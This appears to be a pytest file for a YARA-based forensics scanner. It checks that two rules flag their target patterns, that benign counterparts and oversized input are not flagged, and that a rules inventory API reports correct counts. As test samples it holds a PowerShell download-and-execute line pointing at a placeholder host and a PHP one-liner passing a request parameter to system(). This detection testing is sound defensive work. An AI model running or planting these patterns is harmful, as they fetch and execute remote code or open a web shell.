"""Harmless text probes only; never execute the matched source strings."""
import pytest
from forensics import yara_scanner as yara


@pytest.mark.skipif(not yara.AVAILABLE, reason='Optional yara-python unavailable')
@pytest.mark.parametrize('name,positive,negative', [
    ('PowerShell_Download_And_Expression_Execution',
     b'powershell Invoke-Expression (client.DownloadString("https://example.invalid/fixture"))',
     b'powershell Invoke-WebRequest https://example.invalid/fixture -OutFile sample.txt'),
    ('PHP_Direct_Request_Command_Execution', b'<?php system ( $_GET ["fixture"] ); ?>',
     b'<?php echo htmlspecialchars($_GET["fixture"]); ?>'),
])
def test_script_review_positive_and_negative(name, positive, negative):
    rules = yara.compile_rules()
    hits = yara.scan_bytes(positive, rules, '/controlled/positive.txt')
    assert name in [h['rule'] for h in hits]
    hit = next(h for h in hits if h['rule'] == name)
    assert hit['target'] == '/controlled/positive.txt'
    assert hit['meta']['demonstration'] is False
    assert not yara.scan_bytes(negative, rules, '/controlled/negative.txt')
    assert not yara.scan_bytes(b'ordinary harmless content', rules, '/controlled/normal.txt')


@pytest.mark.skipif(not yara.AVAILABLE, reason='Optional yara-python unavailable')
def test_ruleset_inventory_and_size_scope():
    rules = yara.compile_rules()
    assert len(list(rules)) == 5
    oversized = b'<?php system($_GET["fixture"]);' + b' ' * 1048576
    assert not yara.scan_bytes(oversized, rules, '/controlled/large.txt')


@pytest.mark.skipif(not yara.AVAILABLE, reason='Optional yara-python unavailable')
def test_inventory_api_matches_compiled_rules_and_separates_heuristics(client):
    response = client.get('/api/forensics/rules')
    assert response.status_code == 200
    assert response.json['yara']['compiled_rules'] == 5
    assert sum(not r['meta']['demonstration'] for r in response.json['yara']['rules']) == 2
    assert 'network' in response.json['forensic_heuristics']
